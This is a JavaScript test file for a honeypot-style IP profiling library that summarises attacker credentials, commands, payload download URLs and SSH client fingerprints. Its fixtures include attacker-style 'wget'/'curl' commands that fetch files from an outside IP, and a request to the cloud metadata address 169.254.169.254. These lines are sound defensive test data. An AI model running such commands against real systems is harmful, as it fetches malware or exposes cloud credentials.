const { test, describe } = require('node:test');
const assert = require('node:assert/strict');
const { shapeActivity, payloadUrls, clientIdentity } = require('../lib/ip-profile');

const row = (totals, rest = {}) => ({ totals, ...rest });

describe('shapeActivity', () => {
  test('an address with no events is all zeroes and empty lists', () => {
    // What the scan returns for an address that never connected: aggregates
    // over nothing are NULL, and jsonb_agg of nothing is NULL, not [].
    const a = shapeActivity(
      row({ events: 0, first_seen: null, last_seen: null, from: null }, { creds: null, sessions: null }),
      { scanLimit: 100 }
    );
    assert.equal(a.events, 0);
    assert.equal(a.first_seen, null);
    assert.equal(a.window.capped, false);
    assert.deepEqual(a.top_credentials, []);
    assert.deepEqual(a.recent_sessions, []);
    assert.deepEqual(a.download_urls, { total: 0, rows: [] });
  });

  test('says so when the scan stopped at its limit', () => {
    const from = '2026-11-01T00:00:00+00:00';
    const a = shapeActivity(
      row({ events: 100, first_seen: '2026-01-01T00:00:00+00:00', from, last_seen: '2026-12-01T00:00:00+00:00' }),
      { scanLimit: 100 }
    );
    assert.deepEqual(a.window, {
      capped: true,
      limit: 100,
      from: '2026-11-01T00:00:00.000Z',
      to: '2026-12-01T00:00:00.000Z',
    });
    // The address is older than the window the counts cover.
    assert.equal(a.first_seen, '2026-01-01T00:00:00.000Z');
    assert.equal(shapeActivity(row({ events: 99 }), { scanLimit: 100 }).window.capped, false);
  });

  test('cuts long values but reports how long a command was', () => {
    const a = shapeActivity(
      row(
        { events: 2 },
        {
          creds: [{ username: 'root', password: 'x'.repeat(200), total: 3 }, { username: null, password: '', total: 1 }],
          commands: [{ command: 'A'.repeat(4000), length: 97000, total: 1 }],
        }
      ),
      { scanLimit: 100 }
    );
    assert.equal(a.top_credentials[0].password.length, 120);
    assert.equal(a.top_credentials[1].username, null);
    assert.equal(a.top_commands[0].command.length, 1000);
    assert.equal(a.top_commands[0].length, 97000);
  });

  test('tags commands with the techniques the rest of the site uses', () => {
    const a = shapeActivity(row({ events: 1 }, { commands: [{ command: 'uname -a', length: 8, total: 1 }] }), {
      scanLimit: 100,
    });
    assert.deepEqual(a.top_commands[0].tags, ['T1082']);
  });
});

describe('payloadUrls', () => {
  test('lists each URL once and counts past the ones it returns', () => {
    const commands = Array.from({ length: 12 }, (_, i) => `wget http://9.8.7.6/x${i}; curl http://9.8.7.6/x0`);
    const { total, rows } = payloadUrls(commands, 5);
    assert.equal(total, 12);
    assert.equal(rows.length, 5);
    assert.equal(rows[0], 'http://9.8.7.6/x0');
  });

  test('leaves out shell variables and private addresses', () => {
    assert.equal(payloadUrls(['wget http://$HOST/a', 'curl http://169.254.169.254/latest']).total, 0);
  });
});

describe('clientIdentity', () => {
  test('prefers the fingerprint table and fills each field from the first row that has it', () => {
    // A session can have a banner and no key exchange, or the reverse.
    const c = clientIdentity(
      [{ client_version: 'SSH-2.0-Go', hassh: null }, { client_version: null, hassh: 'abc' }],
      ['SSH-2.0-old'],
      ['old']
    );
    assert.deepEqual(c, { client_version: 'SSH-2.0-Go', hassh: 'abc' });
  });

  test('falls back to the old log lines', () => {
    assert.deepEqual(clientIdentity(null, ['SSH-2.0-PuTTY'], null), { client_version: 'SSH-2.0-PuTTY', hassh: null });
  });

  test('is empty when neither source knows', () => {
    assert.deepEqual(clientIdentity(null, null, null), { client_version: null, hassh: null });
  });
});
